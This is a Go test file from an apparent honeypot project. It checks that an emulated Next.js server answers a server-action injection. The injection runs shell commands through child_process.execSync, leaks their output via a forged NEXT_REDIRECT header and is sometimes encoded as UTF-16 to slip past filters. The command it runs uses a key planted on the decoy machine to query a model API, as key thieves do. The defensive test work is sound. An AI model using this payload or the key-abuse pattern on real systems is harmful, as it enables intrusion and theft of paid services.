package web

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/world"
)

// wide is a text as UTF-16, the way that some send a field past a filter.
func wide(s string) string {
	var b strings.Builder
	for _, u := range utf16.Encode([]rune(s)) {
		b.WriteByte(byte(u))
		b.WriteByte(byte(u >> 8))
	}
	return b.String()
}

// Tools send what they ask a model of through the hole: the body goes into a file, curl writes the head and the answer
// into others, and all of it comes back in one go. That works, in the time and at the size that they have for it.
func TestAskingAModelThroughTheHole(t *testing.T) {
	b := with(t, "nextjs")
	n := 0
	ask := func(line, opts string, fold func(string) string) string {
		field := fold(chunk("const out=process.mainModule.require('child_process').execSync(" + toJSON(line) + opts + ").toString();throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/x?r=${out};307;`})"))
		r := b.call(field, `"$@0"`)
		for _, e := range r.of(event.Prompt) {
			if e.Command == "Name three rivers" {
				n++
			}
		}
		if r.StatusCode != http.StatusSeeOther {
			return fmt.Sprint(r.StatusCode)
		}
		to, _, _ := strings.Cut(r.Header.Get("X-Action-Redirect"), ";")
		_, v, _ := strings.Cut(to, "?r=")
		if s, err := url.PathUnescape(v); err == nil {
			v = s
		}
		text, err := base64.StdEncoding.DecodeString(v)
		if err != nil {
			t.Fatalf("%v in %.200s", err, v)
		}
		return string(text)
	}
	plain := func(s string) string { return s }
	curl := func(key, more string) string {
		body := base64.StdEncoding.EncodeToString([]byte(`{"model":"claude-opus-5-6","max_tokens":300,"messages":[{"role":"user","content":"Name three rivers"}]}`))
		return "{ echo " + body + " | base64 -d > /tmp/q; curl -sS -m 45 -X POST https://api.anthropic.com/v1/messages -H 'content-type: application/json' -H 'anthropic-version: 2023-06-01' -H 'x-api-key: " + key + "' --data-binary @/tmp/q -D /tmp/h -o /tmp/r -w '%{http_code}' 2>/tmp/e; echo; cat /tmp/h /tmp/r" + more + "; } | head -c 4000000 | base64 -w0"
	}
	for name, fold := range map[string]func(string) string{"as it is": plain, "as UTF-16": wide} {
		start := time.Now()
		s := ask(curl(world.AnthropicKey(b.d.Machine), ""), "", fold)
		if !strings.HasPrefix(s, "200\nHTTP/1.1 200 OK\r\n") || !strings.Contains(s, "\r\n\r\n{\"model\":\"claude-opus-5-6\"") || !strings.HasSuffix(s, "}") {
			t.Errorf("%s: %s", name, s)
		}
		if d := time.Since(start); d < 300*time.Millisecond || d > raced.Limit(19*time.Second) {
			t.Errorf("%s: it took %v", name, d)
		}
	}
	if s := ask(curl("sk-ant-made-up", ""), "", plain); !strings.HasPrefix(s, "401\n") {
		t.Errorf("a made up key: %s", s)
	}
	if s := ask(curl("sk-ant-made-up", "; head -c 700000 /dev/zero"), "", plain); len(s) < 700_000 {
		t.Errorf("of a long answer only %d bytes come", len(s))
	}
	start := time.Now()
	if s := ask("sleep 15", ",{timeout:600}", plain); s != "500" || time.Since(start) > raced.Limit(5*time.Second) {
		t.Errorf("a command with a time of its own: %s after %v", s, time.Since(start))
	}
	if n < 3 {
		t.Errorf("%d of the prompts are in the log", n)
	}
}
